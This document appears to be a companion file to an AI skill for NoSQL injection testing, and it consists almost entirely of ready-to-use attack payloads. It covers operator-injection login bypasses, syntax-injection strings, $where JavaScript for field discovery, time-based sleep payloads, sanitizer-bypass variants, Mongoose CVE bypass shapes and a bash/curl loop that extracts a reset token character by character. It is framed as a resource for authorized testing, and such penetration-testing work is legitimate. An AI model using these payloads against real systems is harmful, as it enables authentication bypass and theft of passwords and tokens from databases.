# NoSQL Injection — Payload Arsenal

Companion to [SKILL.md](SKILL.md). Authorized testing only. Use test accounts and canary values; keep timing payloads short.

## 1. Operator injection — JSON body

```json
{"username":"tester1","password":{"$ne":"invalid"}}
{"username":"tester1","password":{"$gt":""}}
{"username":"tester1","password":{"$exists":true}}
{"username":"tester1","password":{"$nin":[]}}
{"username":"tester1","password":{"$regex":".*"}}
{"username":"tester1","password":{"$not":{"$eq":"invalid"}}}
{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}
{"username":{"$in":["admin","administrator","superadmin"]},"password":{"$ne":""}}
{"username":{"$regex":"^test"},"password":{"$ne":""}}
```

## 2. Operator injection — query string, form body, cookie

```text
username=tester1&password[$ne]=invalid
username=tester1&password[$gt]=
username[$regex]=^test&password[$ne]=x
username[$in][]=admin&username[$in][]=root&password[$ne]=x
password%5B%24ne%5D=invalid                        # URL-encoded
Cookie: auth=j:{"username":"tester1","password":{"$ne":""}}   # Express cookie-parser JSON cookie
```

## 3. Syntax injection — detection

```text
'"`{ ;$Foo} $Foo \xYZ
'%22%60%7b%0d%0a%3b%24Foo%7d%0d%0a%24Foo%20%5cxYZ%00
'          \'
' && 0 && 'x          ' && 1 && 'x
'||'1'=='1
```

## 4. Syntax injection — removing conditions (SensePost 2025)

```text
# input concatenated into a JSON filter string, e.g. {"username":"<IN>","job":"IT"}
","username":{"$ne":""},"$where":"1
","username":{"$ne":""},"status":"active
IT","status":"active
# input inside a $where JavaScript string
'||1||'x
'||1%00
'||'X
```

## 5. `$where` JavaScript — boolean and field discovery

```text
{"username":"tester1","$where":"1"}
{"username":"tester1","$where":"0"}
tester1' && this.password.length == 60 || 'a'=='b
tester1' && this.password[0] == '$' || 'a'=='b
tester1' && this.password.match(/^\$2[aby]\$/) || 'a'=='b       # bcrypt-looking hash?
tester1' && this.resetToken!='          vs   tester1' && this.doesnotexist!='
"$where":"Object.keys(this)[1].match('^.{0}p.*')"
"$where":"Object.keys(this).length == 6"
```

## 6. Time-based (only when no response difference exists)

```text
{"$where":"sleep(3000)"}
tester1'+function(x){if(x.password[0]==="a"){sleep(3000)};}(this)+'
tester1'+function(x){var waitTill = new Date(new Date().getTime() + 3000);while((x.password[0]==="a") && waitTill > new Date()){};}(this)+'
```

## 7. `$expr` and aggregation

```json
{"username":"tester1","$expr":{"$eq":[1,1]}}
{"username":"tester1","$expr":{"$eq":[{"$strLenCP":"$password"},60]}}
{"username":"tester1","$expr":{"$eq":[{"$substrCP":["$resetToken",0,1]},"a"]}}
```

## 8. Mongoose populate() match (CVE-2024-53900 / CVE-2025-23061)

Shape only; prove with a boolean or short timing expression, never a command.

```text
populate match filter reaching user input:
  {"$where": "<js>"}                       -> blocked from 8.8.3 at top level
  {"$or": [{"$where": "<js>"}]}           -> bypass fixed in 8.9.5 / 7.8.4 / 6.13.6
```

## 9. Bypass variants for filters and sanitizers

```text
{"password":{"\u0024ne":"x"}}                  # unicode-escaped $ in JSON key
password[%24ne]=x                               # encoded $ only
password[$ne][]=x                               # array wrapping
{"password":{"$regex":"^","$options":"s"}}      # extra option keys some validators ignore
```

## 10. `$regex` extraction loop (bash + curl, own account only)

```bash
# Extract a hex reset token belonging to tester1. Adjust URL, field and charset.
url=https://target.example/api/reset/verify
known=""
for i in $(seq 1 32); do
  for c in 0 1 2 3 4 5 6 7 8 9 a b c d e f; do
    body=$(printf '{"email":"tester1@example.com","token":{"$regex":"^%s%s"}}' "$known" "$c")
    code=$(curl -s -o /dev/null -w '%{http_code}' -H 'Content-Type: application/json' -d "$body" "$url")
    if [ "$code" = "200" ]; then known="$known$c"; echo "$known"; break; fi
  done
  sleep 0.2
done
```

Escape regex metacharacters in non-hex charsets: `. ^ $ * + ? ( ) [ ] { } | \`.

## 11. Other stores

```json
// CouchDB Mango POST /db/_find
{"selector":{"username":"tester1","password":{"$ne":null}}}
{"selector":{"password":{"$regex":"^a"}}}
```

```text
# Elasticsearch query_string fed from a search box
*
role:admin
email:*@internal.example
api_key:/a.*/
```

## Sources

- PortSwigger Academy NoSQL injection — https://portswigger.net/web-security/nosql-injection
- SensePost 2025-03-11 — https://sensepost.com/blog/2025/getting-rid-of-pre-and-post-conditions-in-nosql-injections/
- OPSWAT 2025-02-20 — https://www.opswat.com/blog/technical-discovery-mongoose-cve-2025-23061-cve-2024-53900
- MongoDB `$where` / `$expr` docs; CouchDB Mango docs; Elastic `query_string` docs (links in SKILL.md)
